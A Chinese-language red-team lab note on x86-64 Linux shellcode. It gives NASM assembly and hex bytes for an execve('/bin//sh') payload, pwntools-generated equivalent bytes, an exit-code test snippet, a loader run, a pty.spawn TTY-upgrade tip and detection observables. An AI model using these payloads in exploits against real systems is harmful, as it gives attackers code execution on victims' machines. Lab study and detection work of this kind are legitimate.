# Linux 执行型 shellcode（R-SHC-12）

- 适用系统与版本：Linux x86-64；实测 pwntools、nasm、gcc（Kali Rolling 2026.3）。
- 前提：可执行内存页；x86-64 进程。
- 占位符：`<SHELLCODE_FILE>`。
- 证据状态：靶场实测（`work/redteam/lab-20261224/raw/run9.txt` 第 1–42 行；`run10.txt` 第 1–20、34–36 行）。

## execve('/bin//sh') 的 x86-64 写法

```asm
; ex.asm：xor 清零 → 压字符串 → 取地址 → 系统调用 59
BITS 64
global _start
section .text
_start:
    xor  rsi, rsi
    push rsi
    mov  rbx, 0x68732f2f6e69622f
    push rbx
    push rsp
    pop  rdi
    xor  rdx, rdx
    xor  eax, eax
    mov  al, 59
    syscall
```

```bash
nasm -f bin -o sc_nasm.bin ex.asm
xxd sc_nasm.bin
```

实测输出（26 字节）：

```text
00000000: 4831 f656 48bb 2f62 696e 2f2f 7368 5354  H1.VH./bin//shST
00000010: 5f48 31d2 31c0 b03b 0f05                 _H1.1..;..
```

判读：`eax` 必须先清零再 `mov al, 59`；若直接 `mov al, 59`，寄存器高位的残留值会让系统调用号变成别的值（见 [失败排查.md](失败排查.md)）。

## pwntools 的等价生成

```text
shellcraft.sh size: 48
6a6848b82f62696e2f2f2f73504889e768726901018134240101010131f6566a085e4801e6564889e631d26a3b580f05
```

## exit 收尾片段

```asm
; exit(7)：xor edi,edi; mov dil,7; xor eax,eax; mov al,60; syscall
```

实测：

```text
00000000: 31ff 40b7 07 31c0 b03c 0f05
loader rc=7
```

判读：退出码 7 证明 `exit` 生效；用于“只验证执行、不产生交互”的测试。

## 运行验证

```bash
# 先用 RX 加载器；把 shellcode 文件作为参数
( echo 'echo SHELLCODE_OK; exit'; sleep 1 ) | ./loader sc_nasm.bin
```

实测输出：

```text
SHELLCODE_OK
rc=0
```

## 失败输出与下一分支

- `Segmentation fault` 但字节正确：加载页权限问题（自修改代码需可写）或寄存器高位未清。
- execve 成功但 stdin 没接上：`python3 -c "import pty; pty.spawn('/bin/sh')"` 之类的 TTY 升级另行处理；命令通过管道喂入即可。

## 对应检测观测

- 可执行匿名内存页、`execve` 的进程树事件（父进程为加载器而非 shell）、`/proc/<pid>/maps` 中的无文件映射。

## 来源与许可

- 实测来自 Kali Rolling 2026.3 的 nasm/pwntools/gcc。
